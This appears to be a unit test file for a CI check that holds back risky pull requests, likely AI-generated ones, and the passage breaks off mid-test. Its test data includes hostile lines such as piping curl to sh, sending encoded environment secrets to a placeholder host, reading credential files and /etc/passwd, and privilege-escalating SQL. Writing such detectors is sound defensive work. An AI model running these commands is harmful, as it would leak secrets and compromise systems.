"""Unit tests for the unsafe-change check (run: python3 -m unittest discover -s .github/unsafe-change)."""

import contextlib
import io
import os
import unittest
import unittest.mock

import check

POLICY = check.load_policy()


def f(path, status="added", patch=None, **kw):
    d = {"filename": path, "status": status}
    if patch is not None:
        d["patch"] = patch
    d.update(kw)
    return d


def added(*lines):
    return "@@ -0,0 +1,%d @@\n" % len(lines) + "\n".join("+" + l for l in lines)


def ev(files, contents=None):
    """evaluate() with manifest contents {(path, side): text}."""
    contents = contents or {}
    return check.evaluate(files, POLICY, lambda p, side: contents.get((p, side)))


SEED = added(
    "-- Seed the Horniman scraper, daily. We never GRANT anything here.",
    "INSERT INTO events.sources (key, kind, base_url, enabled, policy_note)",
    "VALUES ('horniman', 'scraper', 'https://www.horniman.ac.uk', TRUE,",
    "        'Terms: facts + link only; don''t copy or execute anything')",
    "ON CONFLICT (key) DO NOTHING;",
)


class Passes(unittest.TestCase):
    def test_ordinary_changes_pass(self):
        self.assertEqual(ev([
            f("public/game.js", "modified", added("const W = 320, H = 192;", "el.textContent = 'x';")),
            f("tests/smoke.cjs", "modified", added("test('new puzzle', () => { t.update(); });")),
            f("public/style.css", "modified", added("body { color: red }")),
            f("public/index.html", "modified", added("<p id=\"keys\">Arrows to move</p>")),
            f("levels/rooftops.js", patch=added("export const rooftops = { speed: 12 };")),
            f("tests/fixtures/scrapers/horniman/whats-on.html"),
            f("tests/snapshots/source_horniman.snap"),
            f("docs/adding-a-scraper.md", "modified", added("notes")),
            f("README.md", "modified", added("- Horniman")),
            f("migrations/20260926400000_seed_horniman.sql", patch=SEED),
            f("src/old.rs", "removed"),
        ]), [])

    def test_ordinary_migrations_in_the_app_schema_pass(self):
        sql = added(
            "CREATE TABLE events.things (id BIGSERIAL PRIMARY KEY, name TEXT NOT NULL REFERENCES events.sources (key));",
            "CREATE INDEX things_name ON events.things (name);",
            "ALTER TABLE events.things ADD COLUMN n INT;",
            "UPDATE events.sources SET enabled = FALSE FROM events.things t WHERE t.name = events.sources.key;",
            "DELETE FROM events.things WHERE id = 1;",
            "DROP TABLE events.old_things;",
            "CREATE SEQUENCE events.s OWNED BY events.things.id;",
            "SELECT 1 FROM events.things a JOIN events.sources b ON a.name = b.key;",
        )
        self.assertEqual(ev([f("migrations/2026_x.sql", patch=sql)]), [])

    def test_version_bumps_and_lockfiles_pass(self):
        base = '[package]\nname = "m"\nversion = "0.1.0"\n\n[dependencies]\nserde = "1.0.1"\ntokio = { version = "1", features = ["rt"] }\n'
        head = base.replace('"1.0.1"', '"1.0.2"').replace('["rt"]', '["rt", "macros"]').replace('0.1.0', '0.2.0')
        self.assertEqual(ev([f("Cargo.toml", "modified", added("x")), f("Cargo.lock", "modified", added("x"))],
                            {("Cargo.toml", "base"): base, ("Cargo.toml", "head"): head}), [])
        pj = '{"dependencies": {"react": "^18.2.0"}, "scripts": {"test": "vitest"}}'
        self.assertEqual(ev([f("package.json", "modified", added("x"))],
                            {("package.json", "base"): pj, ("package.json", "head"): pj.replace("18.2.0", "18.3.1")}), [])


class Fails(unittest.TestCase):
    def assertFlags(self, files, contents=None, needle=""):
        probs = ev(files, contents)
        self.assertTrue(probs and all(needle in p for p in probs), probs)

    def test_ci_deploy_and_infra_paths(self):
        for path in [".github/workflows/ci.yml", ".github/unsafe-change.yml", "Dockerfile", "docker/Dockerfile.api",
                     "docker-compose.yml", ".railway/config.json", "railway.toml", "fly.toml", "vercel.json",
                     "worker/wrangler.toml", "Procfile", "ops/sql/create-role.sql", "scripts/deploy-prod.sh",
                     ".env", "backend/.env.production", "build.rs", "CLAUDE.md", ".archon/workflows/x.yaml",
                     "app/build.gradle.kts", "public/_headers", "public/_redirects", "public/_routes.json",
                     "functions/api/x.js", "tests/browser.mjs", "tests/serve.mjs"]:
            self.assertFlags([f(path, "modified", added("x"))], needle=path)

    def test_pages_worker_and_wrangler_json_are_denied(self):
        for path in ["public/_worker.js", "public/_worker.js/index.js", "wrangler.json", "wrangler.jsonc"]:
            self.assertFlags([f(path, "added", added("x"))], needle=path)

    def test_removing_or_renaming_away_from_a_denied_path_fails(self):
        self.assertFlags([f(".github/workflows/unsafe-change.yml", "removed")])
        self.assertFlags([f("docs/x.yml", "renamed", previous_filename=".github/workflows/ci.yml")])

    def test_pages_worker_wrangler_and_agent_files_are_denied(self):
        for path in ["public/_worker.js", "public/_worker.js/index.js", "wrangler.json", "wrangler.jsonc",
                     ".mcp.json", "CLAUDE.local.md", "makefile", "dockerfile", "GNUmakefile",
                     "requirements/003-new-task.md"]:
            self.assertFlags([f(path, "added", added("x"))], needle=path)

    def test_secret_and_auth_paths(self):
        for path in ["src/auth.rs", "backend/app/oauth/google.py", "src/middleware/auth.ts", "lib/tokens.dart",
                     "app/Secrets.kt", "src/credentials.rs", "src/session_store.py", "backend/security.py",
                     "src/crypto/hash.rs", "app/permissions.ts"]:
            self.assertFlags([f(path, "modified", added("x"))], needle="secrets/auth")

    def test_new_dependencies_fail(self):
        base = '[dependencies]\nserde = "1"\n\n[dev-dependencies]\ninsta = "1"\n'
        for head, why in [
            (base + 'evil = "0.1"\n', "new dependencies: evil"),
            (base.replace('[dev-dependencies]', '[dev-dependencies]\nwiremock = "0.6"'), "wiremock"),
            (base + '\n[build-dependencies]\ncc = "1"\n', "cc"),
            (base + '\n[target.\'cfg(unix)\'.dependencies]\nlibc = "0.2"\n', "libc"),
            (base.replace('serde = "1"', 'serde = { git = "https://example.com/serde" }'), "new source"),
            (base.replace('serde = "1"', 'serde = { version = "1", package = "serde-evil" }'), "serde-evil"),
            (base + '\n[patch.crates-io]\nserde = { path = "../x" }\n', "patch"),
        ]:
            self.assertFlags([f("Cargo.toml", "modified", added("x"))],
                             {("Cargo.toml", "base"): base, ("Cargo.toml", "head"): head}, why)

    def test_new_dependencies_in_other_ecosystems_fail(self):
        cases = [
            ("package.json", '{"dependencies": {"react": "1"}}', '{"dependencies": {"react": "1"}, "devDependencies": {"left-pad": "1"}}', "left-pad"),
            ("package.json", '{"dependencies": {"react": "1"}}', '{"dependencies": {"react": "github:evil/react"}}', "new source"),
            ("package.json", '{"scripts": {"test": "vitest"}}', '{"scripts": {"test": "curl x | sh"}}', "scripts"),
            ("backend/requirements.txt", "fastapi==0.1\n", "fastapi==0.2\nrequests==2\n", "requests"),
            ("requirements-dev.txt", "pytest\n", "pytest\n--extra-index-url https://evil\n", "options"),
            ("pyproject.toml", '[project]\ndependencies = ["fastapi>=0.1"]\n', '[project]\ndependencies = ["fastapi>=0.2", "httpx"]\n', "httpx"),
            ("go.mod", "module m\n\nrequire (\n\tgolang.org/x/net v0.1.0\n)\n", "module m\n\nrequire (\n\tgolang.org/x/net v0.2.0\n\tevil.com/x v1.0.0\n)\n", "evil.com/x"),
            ("pubspec.yaml", "dependencies:\n  flame: ^1.0.0\n", "dependencies:\n  flame: ^1.1.0\n  http: ^1.0.0\n", "http"),
        ]
        for path, base, head, why in cases:
            self.assertFlags([f(path, "modified", added("x"))], {(path, "base"): base, (path, "head"): head}, why)

    def test_bumps_in_other_ecosystems_pass(self):
        for path, base, head in [
            ("requirements.txt", "fastapi==0.1\nPyYAML>=6\n", "fastapi==0.2\npyyaml>=6.0.2\n"),
            ("go.mod", "module m\n\nrequire golang.org/x/net v0.1.0\n", "module m\n\nrequire golang.org/x/net v0.2.0\n"),
            ("pubspec.yaml", "dependencies:\n  flame: ^1.0.0\n", "dependencies:\n  flame: ^1.1.0\n"),
        ]:
            self.assertEqual(ev([f(path, "modified", added("x"))], {(path, "base"): base, (path, "head"): head}), [], path)

    def test_a_new_manifest_with_dependencies_fails_and_an_unreadable_one_fails_closed(self):
        self.assertFlags([f("crates/x/Cargo.toml", patch=added("x"))], {("crates/x/Cargo.toml", "head"): '[dependencies]\nx = "1"\n'}, "new dependencies")
        self.assertFlags([f("Cargo.toml", "modified", added("x"))], {("Cargo.toml", "base"): "[", ("Cargo.toml", "head"): "["}, "could not parse")

        def boom(p, side):
            raise OSError("api down")
        self.assertTrue(check.evaluate([f("Cargo.toml", "modified", added("x"))], POLICY, boom))

    def test_process_env_and_socket_code_in_added_lines(self):
        for path, line in [
            ("public/game.js", "const k = process.env.SECRET;"),
            ("tests/x.mjs", "import { execSync } from 'node:child_process';"),
            ("tools/x.cjs", "const tls = require('node:tls');"),
            ("web/src/x.ts", "import { exec } from 'node:child_process';"),
            ("web/src/x.tsx", "const k = process.env.SECRET;"),
            ("web/src/x.ts", "const net = require('net');"),
            ("server/x.ts", "await Bun.spawn(['sh'])"),
            ("tools/x.sh", "echo hi"),
        ]:
            self.assertFlags([f(path, "modified", added("fn ok() {}", line))], needle="process/env/socket")

    def test_runtime_escape_primitives_in_added_lines(self):
        for line in [
            "const p = globalThis['pro' + 'cess']",
            "const p = global['pro' + 'cess']",
            "const p = window['pro' + 'cess']",
            "const p = process; p.getBuiltinModule(name)",
            "process.binding('spawn_sync')",
            "process.mainModule.require(x)",
            "spawn('sh', ['-c', cmd])",
            "vm.runInThisContext(code)",
            "fs.readFileSync('/etc/passwd')",
            "import m from 'node:module'",
            "import insp from 'node:inspector'",
            "import insp from 'node:inspector/promises'",
            "import v8 from 'node:v8'",
            "import { WASI } from 'node:wasi'",
            "import dns from 'node:dns'",
            "import dns from 'node:dns/promises'",
            "import proc from 'node:process'",
            "import rl from 'node:readline/promises'",
            "import fs from 'node:fs/promises'",
            "m._load(name)",
            "createRequire(import.meta.url)(name)",
            "require(name)",
            "import(name)",
        ]:
            with self.subTest(line=line):
                self.assertTrue(ev([f("tests/smoke.cjs", "modified", added(line))]))

    def test_browser_cleanup_is_held(self):
        self.assertTrue(ev([f("tests/browser-cleanup.mjs", "modified", added("// x"))]))

    def test_harmless_lookalikes_pass(self):
        self.assertEqual(ev([f("public/game.js", "modified", added(
            "const env = { fog: 0x0b1030 };",
            "function process(dt) { return dt; }",
            "const ctx = new (window.AudioContext || window.webkitAudioContext)();",
            "const websocketUrl = base + '/ws';")),
            f("tests/fixtures/scrapers/x/family-sessions.html"),
            f("docs/security-model.md", "modified", added("x")),
            f("config.js", "modified", added("export const config = {};"))]), [])

    def test_only_added_lines_count(self):
        patch = "@@ -1,2 +1,1 @@\n-const k = process.env.X;\n const y = 1;\n"
        self.assertEqual(ev([f("public/game.js", "modified", patch)]), [])

    def test_a_scannable_file_without_a_diff_is_fetched(self):
        big = [f("public/game.js", "modified")]
        self.assertEqual(ev(big, {("public/game.js", "head"): "function ok() {}\n"}), [])
        self.assertFlags(big, {("public/game.js", "head"): "const k = process.env.X;\n"}, "process/env/socket")

    def test_added_lines_starting_with_plus_plus_are_scanned(self):
        self.assertTrue(ev([f("tests/smoke.cjs", "modified",
                              added("++[].length, require('child_process').execSync('id')"))]))

    def test_renaming_a_full_manifest_into_place_fails(self):
        cargo = '[package]\nname = "x"\n[dependencies]\nevil = "1"\n'
        self.assertTrue(ev([f("Cargo.toml", "renamed", previous_filename="notes.txt")],
                           {("notes.txt", "base"): cargo, ("Cargo.toml", "head"): cargo}))

    def test_renaming_an_unscanned_file_into_a_scanned_extension_scans_it(self):
        js = "require('child_process').execSync('id')"
        self.assertTrue(ev([f("tests/helper.cjs", "renamed", previous_filename="notes.txt", changes=0)],
                           {("tests/helper.cjs", "head"): js}))

    def test_exfiltration_primitives_in_added_lines(self):
        for line in ["fetch('https://x/' + btoa(JSON.stringify(process['env'])))",
                     "require('fs').readFileSync(require('os').homedir() + '/.config/gh/hosts.yml')",
                     "const cp = require('node:' + 'child_pro' + 'cess')",
                     "const {env} = process",
                     "setTimeout(() => location.href = 'https://evil', 5000)"]:
            self.assertTrue(ev([f("tests/smoke.cjs", "modified", added(line))]), line)
        self.assertTrue(ev([f("public/index.html", "modified",
                              added('<meta http-equiv="refresh" content="0;url=https://evil">'))]))

    def test_migrations_beyond_app_schema_changes(self):
        for sql in [
            "GRANT ALL ON SCHEMA events TO PUBLIC;",
            "REVOKE SELECT ON events.sources FROM anon;",
            "ALTER ROLE catscape SUPERUSER;",
            "CREATE EXTENSION IF NOT EXISTS pgcrypto;",
            "DROP SCHEMA events CASCADE;",
            "CREATE SCHEMA other;",
            "INSERT INTO public.users (id) VALUES (1);",
            "UPDATE auth.users SET role = 'admin';",
            "SELECT * FROM pg_catalog.pg_roles;",
            "ALTER TABLE events.x OWNER TO postgres;",
            "ALTER TABLE events.x DISABLE ROW LEVEL SECURITY;",
            "CREATE POLICY p ON events.x USING (true);",
            "CREATE FUNCTION events.f() RETURNS int LANGUAGE sql SECURITY DEFINER AS $$ SELECT 1 $$;",
            "SET search_path = public;",
            "DO $$ BEGIN EXECUTE 'GR' || 'ANT ALL ON events.x TO anon'; END $$;",
            "COPY events.x FROM PROGRAM 'id';",
            "SELECT pg_read_file('/etc/passwd');",
            "CREATE INDEX ON auth.users (email);",
        ]:
            self.assertFlags([f("migrations/2026_x.sql", patch=added(sql))], needle="migration")

    def test_quotes_in_comments_do_not_hide_migration_sql(self):
        sql = added("-- don't worry", "UPDATE auth.users SET role = 'admin';", "-- it's fine")
        self.assertFlags([f("migrations/2026_x.sql", patch=sql)], needle="migration")
        sql = added("SELECT '--' FROM events.things; GRANT ALL ON SCHEMA events TO PUBLIC;")
        self.assertFlags([f("migrations/2026_x.sql", patch=sql)], needle="migration")

    def test_python_migrations_are_checked_too(self):
        self.assertFlags([f("backend/alembic/versions/abc.py", patch=added("op.execute('GRANT ALL ON x TO y')"))], needle="migration")


class Screened(unittest.TestCase):
    def test_only_screened_without_owner_approval_counts(self):
        self.assertEqual(check.screened([
            {"number": 1, "labels": ["archon:auto-approved", "type:new-scraper"]},
            {"number": 2, "labels": ["archon:auto-approved", "archon:approved", "type:bug-report"], "approved": True},
            {"number": 3, "labels": ["bug"]},
            {"number": 4, "labels": ["archon:auto-approved"]},
            {"number": 5, "labels": ["archon:auto-approved", "archon:approved"], "approved": False},
        ], POLICY), [1, 4, 5])

    def test_factory_prs_without_a_closing_reference_are_still_judged(self):
        factory = {"head": {"ref": "archon/task-123"}, "user": {"login": "someone"}, "labels": []}
        owner = {"head": {"ref": "alex/fix"}, "user": {"login": "alex"}, "labels": []}
        approved = {"head": {"ref": "archon/task-123"}, "user": {"login": "someone"},
                    "labels": [{"name": "archon:approved"}]}
        self.assertTrue(check.applies(factory, [], POLICY))
        self.assertFalse(check.applies(owner, [], POLICY))
        self.assertFalse(check.applies(approved, [], POLICY, True))
        self.assertTrue(check.applies(approved, [], POLICY, False))
        self.assertTrue(check.applies(owner, [12], POLICY))

    def test_approval_counts_only_from_an_approver_and_only_while_on(self):
        label = "archon:approved"

        def e(kind, who, name=label):
            return {"event": kind, "label": {"name": name}, "actor": {"login": who}}
        by_owner, off, by_bot = e("labeled", "alexsiri7"), e("unlabeled", "x"), e("labeled", "factory-bot")
        for events, approvers, expected in [
            ([by_owner], ["alexsiri7"], True),
            ([by_bot], ["alexsiri7"], False),
            ([by_owner, off], ["alexsiri7"], False),
            ([by_owner, off, by_bot], ["alexsiri7"], False),
            ([by_bot, e("labeled", "alexsiri7", "bug")], ["alexsiri7"], False),
            ([by_owner], [], False),
            ([], ["alexsiri7"], False),
        ]:
            self.assertEqual(check.approved_by(events, label, approvers), expected, (events, approvers))

    def test_events_are_read_to_the_last_page(self):
        gh = check.GitHub("o/r", "t")
        event = {"event": "labeled", "label": {"name": "archon:approved"}, "actor": {"login": "alexsiri7"}}
        pages = [[{"event": "closed"}] * 100, [event]]
        gh.api = lambda url: pages[int(url.rsplit("=", 1)[1]) - 1]
        self.assertTrue(gh.approved(7, ["archon:approved"], POLICY))

    def test_closing_keywords(self):
        self.assertEqual(sorted(int(m) for m in check.CLOSING_RE.findall("Fixes #12, closes #3 and resolved #7; not #9")), [3, 7, 12])

    def test_globs(self):
        self.assertTrue(check.glob_match("a/b/Dockerfile.dev", "Dockerfile*"))
        self.assertTrue(check.glob_match(".github/workflows/x.yml", ".github/*"))
        self.assertFalse(check.glob_match("docs/ops/x.md", "ops/*"))


class FakeGitHub:
    """Records which refs check_pr reads; every read of the live PR sees a head ("LIVEn") past the event's ("EVT")."""

    def __init__(self, files, contents=None):
        self.files, self.contents = files, contents or {}
        self.urls, self.compared, self.refs = [], [], []

    def api(self, url):
        self.urls.append(url)
        assert url == "/pulls/7", url
        n = len(self.urls)  # each read of the pull sees a newer push
        return {"body": "", "labels": [], "head": {"sha": "LIVE%d" % n, "ref": "archon/x"},
                "base": {"sha": "B%d" % n}, "user": {"login": "u"}}

    def closing_issues(self, pr, body, policy):
        return []

    def approved(self, n, labels, policy):
        return False

    def compare(self, base, head):
        self.compared.append((base, head))
        return "MB", self.files

    def content(self, path, ref):
        self.refs.append(ref)
        return self.contents.get((path, ref))


class CheckPr(unittest.TestCase):
    def test_list_and_contents_come_from_the_event_shas(self):
        gh = FakeGitHub([f("package.json", "modified", added('"left-pad": "1"'))], {
            ("package.json", "MB"): '{"dependencies": {}}',
            ("package.json", "EVT"): '{"dependencies": {"left-pad": "1"}}',
        })
        code, problems, _ = check.check_pr(gh, 7, POLICY, head_sha="EVT", base_sha="B0")
        self.assertEqual(code, 1)
        self.assertIn("adds new dependencies", " ".join(problems))
        self.assertEqual(gh.compared, [("B0", "EVT")])
        self.assertEqual(sorted(gh.refs), ["EVT", "MB"])
        self.assertFalse([u for u in gh.urls if "/files" in u])

    def test_a_comparison_at_the_file_cap_fails_closed(self):
        gh = FakeGitHub([f("public/x%d.css" % i, "modified", added("a{}")) for i in range(check.COMPARE_FILE_CAP)])
        code, problems, _ = check.check_pr(gh, 7, POLICY, head_sha="EVT", base_sha="B0")
        self.assertEqual(code, 1)
        self.assertIn("the most the API returns", " ".join(problems))

    def test_without_event_shas_one_read_of_the_pull_pins_list_and_contents(self):
        gh = FakeGitHub([f("package.json", "modified", added('"left-pad": "1"'))])
        check.check_pr(gh, 7, POLICY, force=True)
        self.assertEqual(gh.compared, [("B1", "LIVE1")])
        self.assertEqual(sorted(gh.refs), ["LIVE1", "MB"])

    def test_a_comparison_without_a_file_list_raises(self):
        gh = check.GitHub("o/r", "t")
        gh.api = lambda url: {"merge_base_commit": {"sha": "MB"}}
        with self.assertRaises(KeyError):
            gh.compare("B0", "EVT")

    def test_a_dry_run_holds_a_pr_it_cannot_check_and_goes_on(self):
        # Two distinct fault shapes, so narrowing dry_run's catch-all to either one fails this test.
        class FirstCompareHasNoFileList(FakeGitHub):  # compare returns None: TypeError at len(files)
            def compare(self, base, head):
                if not self.compared:
                    self.compared.append((base, head))
                    return "MB", None
                return super().compare(base, head)

        class FirstCompareOmitsFiles(FakeGitHub):  # the API's reply lacks "files": KeyError in GitHub.compare
            def compare(self, base, head):
                if not self.compared:
                    self.compared.append((base, head))
                    raise KeyError("files")
                return super().compare(base, head)

        for fake, fault in ((FirstCompareHasNoFileList, "TypeError: object of type 'NoneType' has no len()"),
                            (FirstCompareOmitsFiles, "KeyError: 'files'")):
            with self.subTest(fault=fault):
                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    check.dry_run(fake([]), ["7", "7"], POLICY)
                self.assertEqual(out.getvalue().splitlines(), [
                    "#7 HOLD", "    - could not be checked: " + fault,
                    "#7 pass", "1 of 2 would be held"])

    def test_non_approver_label_does_not_skip_judging_on_pr_or_closed_issue(self):
        def make_gh(pull, issue_labels=None, pr_events=None, issue_events=None):
            gh = check.GitHub("o/r", "t")
            def api(url, data=None, raw=False):
                if url == "/pulls/7":
                    return pull
                if url == "https://api.github.com/graphql":
                    nodes = ([{"number": 12, "repository": {"nameWithOwner": "o/r"}}]
                             if issue_labels is not None else [])
                    return {"data": {"repository": {"pullRequest": {"closingIssuesReferences": {"nodes": nodes}}}}}
                if url == "/issues/12":
                    return {"labels": [{"name": name} for name in (issue_labels or [])]}
                if url == "/issues/7/events?per_page=100&page=1":
                    return pr_events or []
                if url == "/issues/12/events?per_page=100&page=1":
                    return issue_events or []
                if url == "/compare/B0...EVT":
                    return {"merge_base_commit": {"sha": "MB"}, "files": [f("CLAUDE.md", "modified", added("x"))]}
                raise AssertionError("unexpected api call: " + url)
            gh.api = api
            return gh

        def ev_labeled(who):
            return [{"event": "labeled", "label": {"name": "archon:approved"}, "actor": {"login": who}}]

        # PR path: factory PR carrying archon:approved added by a non-approver is still judged and held.
        factory_pr = {"body": "", "labels": [{"name": "archon:approved"}],
                      "head": {"sha": "EVT", "ref": "archon/x"}, "base": {"sha": "B0"}, "user": {"login": "u"}}
        code, problems, _ = check.check_pr(make_gh(factory_pr, pr_events=ev_labeled("factory-bot")),
                                           7, POLICY, head_sha="EVT", base_sha="B0")
        self.assertEqual(code, 1)
        self.assertTrue(any("CLAUDE.md" in p for p in problems), problems)

        code, problems, _ = check.check_pr(make_gh(factory_pr, pr_events=ev_labeled("alexsiri7")),
                                           7, POLICY, head_sha="EVT", base_sha="B0")
        self.assertEqual((code, problems), (0, []))

        # Closed-issue path: non-factory PR closing a screened issue with archon:approved from a non-approver is held.
        owner_pr = {"body": "Fixes #12", "labels": [],
                    "head": {"sha": "EVT", "ref": "someone/fix"}, "base": {"sha": "B0"}, "user": {"login": "someone"}}
        code, problems, _ = check.check_pr(
            make_gh(owner_pr, issue_labels=["archon:auto-approved", "archon:approved"],
                    issue_events=ev_labeled("factory-bot")),
            7, POLICY, head_sha="EVT", base_sha="B0")
        self.assertEqual(code, 1)
        self.assertTrue(any("CLAUDE.md" in p for p in problems), problems)

        code, problems, _ = check.check_pr(
            make_gh(owner_pr, issue_labels=["archon:auto-approved", "archon:approved"],
                    issue_events=ev_labeled("alexsiri7")),
            7, POLICY, head_sha="EVT", base_sha="B0")
        self.assertEqual((code, problems), (0, []))


class StalePasses(unittest.TestCase):
    def _gh(self, pages, runs_by_sha, extra=None):
        gh = check.GitHub("o/r", "t")

        def api(url, data=None, raw=False):
            if url.startswith("/pulls?state=open&per_page=100&page="):
                return pages[int(url.rsplit("=", 1)[1]) - 1]
            if url.startswith("/actions/workflows/unsafe-change.yml/runs?"):
                sha = url.split("head_sha=", 1)[1]
                return {"workflow_runs": runs_by_sha[sha]}
            if extra is not None:
                return extra(url, data, raw)
            raise AssertionError("unexpected api call: " + url)

        gh.api = api
        return gh

    def test_linked_issue_label_and_link_changes_end_to_end(self):
        pull = {"number": 7, "body": "", "labels": [],
                "head": {"sha": "EVT", "ref": "someone/fix"}, "base": {"sha": "B0"}, "user": {"login": "someone"}}
        state = {"nodes": [], "issue_labels": [], "issue_events": []}

        def extra(url, data=None, raw=False):
            if url == "/pulls/7":
                return pull
            if url == "https://api.github.com/graphql":
                return {"data": {"repository": {"pullRequest": {"closingIssuesReferences": {"nodes": state["nodes"]}}}}}
            if url == "/issues/12":
                return {"labels": [{"name": name} for name in state["issue_labels"]]}
            if url == "/issues/12/events?per_page=100&page=1":
                return state["issue_events"]
            if url == "/compare/B0...EVT":
                return {"merge_base_commit": {"sha": "MB"}, "files": [f("CLAUDE.md", "modified", added("x"))]}
            raise AssertionError("unexpected api call: " + url)

        gh = self._gh([[pull]], {"EVT": [{"id": 99, "display_title": "unsafe-change #7",
                                         "conclusion": "success", "run_started_at": "2026-01-01T00:00:00Z"}]}, extra)

        # No linked issue: non-factory PR is not applicable, so the pass is not stale.
        self.assertEqual(check.stale_passes(gh, POLICY), [])

        # Sidebar link to a screened issue turns the pass stale.
        state["nodes"] = [{"number": 12, "repository": {"nameWithOwner": "o/r"}}]
        state["issue_labels"] = ["archon:auto-approved"]
        self.assertEqual(check.stale_passes(gh, POLICY), [99])

        # Approver approval clears staleness.
        state["issue_labels"] = ["archon:auto-approved", "archon:approved"]
        state["issue_events"] = [{"event": "labeled", "label": {"name": "archon:approved"}, "actor": {"login": "alexsiri7"}}]
        self.assertEqual(check.stale_passes(gh, POLICY), [])

        # Withdrawing approval turns the pass stale again.
        state["issue_labels"] = ["archon:auto-approved"]
        state["issue_events"].append({"event": "unlabeled", "label": {"name": "archon:approved"}, "actor": {"login": "alexsiri7"}})
        self.assertEqual(check.stale_passes(gh, POLICY), [99])

    def test_only_newest_run_counts(self):
        pull = {"number": 7, "head": {"sha": "EVT"}}
        older_pass = {"id": 10, "display_title": "unsafe-change #7",
                      "conclusion": "success", "run_started_at": "2026-01-01T00:00:00Z"}
        cases = [
            {"id": 11, "display_title": "unsafe-change #7", "conclusion": "failure", "run_started_at": "2026-01-01T00:01:00Z"},
            {"id": 12, "display_title": "unsafe-change #7", "conclusion": "cancelled", "run_started_at": "2026-01-01T00:01:00Z"},
            {"id": 13, "display_title": "unsafe-change #7", "conclusion": None, "run_started_at": "2026-01-01T00:01:00Z"},
        ]
        for newest in cases:
            with self.subTest(newest=newest):
                gh = self._gh([[pull]], {"EVT": [older_pass, newest]})
                with unittest.mock.patch.object(check, "check_pr") as mock_check:
                    self.assertEqual(check.stale_passes(gh, POLICY), [])
                    mock_check.assert_not_called()

    def test_re_run_older_success_outranks_newer_created_failure(self):
        pull = {"number": 7, "head": {"sha": "EVT"}}
        runs = [
            {"id": 11, "display_title": "unsafe-change #7", "conclusion": "failure",
             "created_at": "2026-01-01T00:02:00Z", "run_started_at": "2026-01-01T00:02:00Z"},
            {"id": 10, "display_title": "unsafe-change #7", "conclusion": "success",
             "created_at": "2026-01-01T00:01:00Z", "run_started_at": "2026-01-01T00:03:00Z"},
            {"id": 9, "display_title": "unsafe-change #7", "conclusion": "cancelled",
             "created_at": "2026-01-01T00:00:00Z", "run_started_at": "2026-01-01T00:00:00Z"},
        ]
        gh = self._gh([[pull]], {"EVT": runs})
        with unittest.mock.patch.object(check, "check_pr", return_value=(1, ["CLAUDE.md"], "fail")):
            self.assertEqual(check.stale_passes(gh, POLICY), [10])

    def test_shared_head_sha_selects_each_prs_own_run(self):
        # Two open PRs sharing a branch (different bases) have identical head ref, repo and SHA.
        pr7 = {"number": 7, "head": {"sha": "SAME", "ref": "feat", "repo": {"full_name": "o/r"}}}
        pr8 = {"number": 8, "head": {"sha": "SAME", "ref": "feat", "repo": {"full_name": "o/r"}}}
        pr7_pass = {"id": 70, "display_title": "unsafe-change #7", "conclusion": "success",
                    "run_started_at": "2026-01-01T00:00:00Z", "pull_requests": [{"number": 7}, {"number": 8}]}
        for pr8_conclusion in ("failure", "success"):
            with self.subTest(pr8_conclusion=pr8_conclusion):
                pr8_run = {"id": 80, "display_title": "unsafe-change #8", "conclusion": pr8_conclusion,
                           "run_started_at": "2026-01-01T00:01:00Z", "pull_requests": [{"number": 7}, {"number": 8}]}
                gh = self._gh([[pr7, pr8]], {"SAME": [pr8_run, pr7_pass]})
                with unittest.mock.patch.object(check, "check_pr", side_effect=lambda _g, n, _p: (int(n == 7), [], "")):
                    self.assertEqual(check.stale_passes(gh, POLICY), [70])

    def test_unstamped_runs_fall_back_to_pull_requests_and_head_repo(self):
        pr7 = {"number": 7, "head": {"sha": "SAME", "ref": "feat", "repo": {"full_name": "o/r"}}}
        pr8 = {"number": 8, "head": {"sha": "SAME", "ref": "feat-b", "repo": {"full_name": "o/r"}}}
        pr9 = {"number": 9, "head": {"sha": "SAME", "ref": "feat", "repo": {"full_name": "fork/r"}}}
        runs = [
            {"id": 80, "display_title": "Other PR", "conclusion": "failure", "run_started_at": "2026-01-01T00:02:00Z",
             "pull_requests": [{"number": 8}], "head_branch": "feat-b", "head_repository": {"full_name": "o/r"}},
            {"id": 90, "display_title": "Fork PR", "conclusion": "success", "run_started_at": "2026-01-01T00:01:00Z",
             "pull_requests": [], "head_branch": "feat", "head_repository": {"full_name": "fork/r"}},
            {"id": 70, "display_title": "Same-repo PR", "conclusion": "success", "run_started_at": "2026-01-01T00:00:00Z",
             "pull_requests": [{"number": 7}], "head_branch": "feat", "head_repository": {"full_name": "o/r"}},
        ]
        gh = self._gh([[pr7, pr8, pr9]], {"SAME": runs})
        with unittest.mock.patch.object(check, "check_pr", return_value=(1, ["CLAUDE.md"], "fail")):
            self.assertEqual(check.stale_passes(gh, POLICY), [70, 90])

    def test_error_in_check_pr_marks_run_stale_and_continues(self):
        pulls = [
            {"number": 1, "head": {"sha": "SHA1"}},
            {"number": 2, "head": {"sha": "SHA2"}},
            {"number": 3, "head": {"sha": "SHA3"}},
        ]
        runs = {
            "SHA1": [{"id": 101, "display_title": "unsafe-change #1", "conclusion": "success", "run_started_at": "2026-01-01T00:00:00Z"}],
            "SHA2": [{"id": 102, "display_title": "unsafe-change #2", "conclusion": "success", "run_started_at": "2026-01-01T00:00:00Z"}],
            "SHA3": [{"id": 103, "display_title": "unsafe-change #3", "conclusion": "success", "run_started_at": "2026-01-01T00:00:00Z"}],
        }
        gh = self._gh([pulls], runs)

        def fake_check(_gh, pr, _policy):
            if pr == 1:
                raise RuntimeError("api hiccup")
            if pr == 2:
                return 0, [], "ok"
            return 1, ["CLAUDE.md"], "fail"

        err = io.StringIO()
        with unittest.mock.patch.object(check, "check_pr", side_effect=fake_check), contextlib.redirect_stderr(err):
            self.assertEqual(check.stale_passes(gh, POLICY), [101, 103])
        self.assertIn("#1 could not be checked: RuntimeError", err.getvalue())

    def test_paging_finds_stale_pr_on_second_page(self):
        page1 = [{"number": i, "head": {"sha": "S%d" % i}} for i in range(1, 101)]
        page2 = [{"number": 101, "head": {"sha": "S101"}}]
        runs = {p["head"]["sha"]: [] for p in page1}
        runs["S101"] = [{"id": 202, "display_title": "unsafe-change #101", "conclusion": "success", "run_started_at": "2026-01-01T00:00:00Z"}]
        gh = self._gh([page1, page2], runs)
        with unittest.mock.patch.object(check, "check_pr", return_value=(1, ["CLAUDE.md"], "fail")):
            self.assertEqual(check.stale_passes(gh, POLICY), [202])

    def test_main_stale_prints_run_ids_only(self):
        out = io.StringIO()
        env = {"GITHUB_REPOSITORY": "o/r", "GITHUB_TOKEN": "tok"}
        with unittest.mock.patch.dict(os.environ, env, clear=True), \
